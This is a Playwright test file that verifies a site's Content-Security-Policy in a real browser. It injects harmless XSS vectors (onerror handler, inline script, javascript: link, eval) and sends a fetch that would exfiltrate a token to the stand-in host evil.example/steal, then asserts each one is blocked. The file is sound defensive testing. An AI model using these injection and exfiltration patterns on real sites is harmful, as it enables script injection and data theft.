import { expect, test } from '@playwright/test';

/** The live site's Content-Security-Policy, in a real browser (D-452). */
test('code that someone slipped into the page does not run', async ({ page }) => {
  await page.goto('/');
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
  const ran = await page.evaluate(async () => {
    const w = window as unknown as { hacked?: string[] };
    w.hacked = [];
    const img = document.createElement('div');
    img.innerHTML = `<img src="/nope.png" onerror="window.hacked.push('handler')">`;
    const inline = document.createElement('script');
    inline.textContent = "window.hacked.push('inline')";
    const link = document.createElement('a');
    link.href = "javascript:window.hacked.push('link')";
    document.body.append(img, inline, link);
    link.click();
    // From a timer, because Playwright lets code it runs itself use eval.
    setTimeout(() => new Function("window.hacked.push('eval')")());
    await new Promise((r) => setTimeout(r, 500));
    return w.hacked;
  });
  expect(ran).toEqual([]);
});

test('data can only go to the services the app uses', async ({ page }) => {
  await page.goto('/');
  const sent = await page.evaluate(() =>
    fetch('https://evil.example/steal', { method: 'POST', mode: 'no-cors', body: 'token' }).then(
      () => 'sent',
      () => 'blocked',
    ),
  );
  const blocked = await page.evaluate(
    () =>
      new Promise<string>((resolve) => {
        document.addEventListener('securitypolicyviolation', (e) => resolve(e.violatedDirective));
        setTimeout(() => resolve('allowed'), 2_000);
        void fetch('https://evil.example/steal', { mode: 'no-cors' }).catch(() => undefined);
      }),
  );
  expect([sent, blocked]).toEqual(['blocked', 'connect-src']);
});

test('no other site can show the app in a frame', async ({ request }) => {
  const headers = (await request.get('/')).headers();
  expect(headers['x-frame-options']).toBe('DENY');
  expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
});
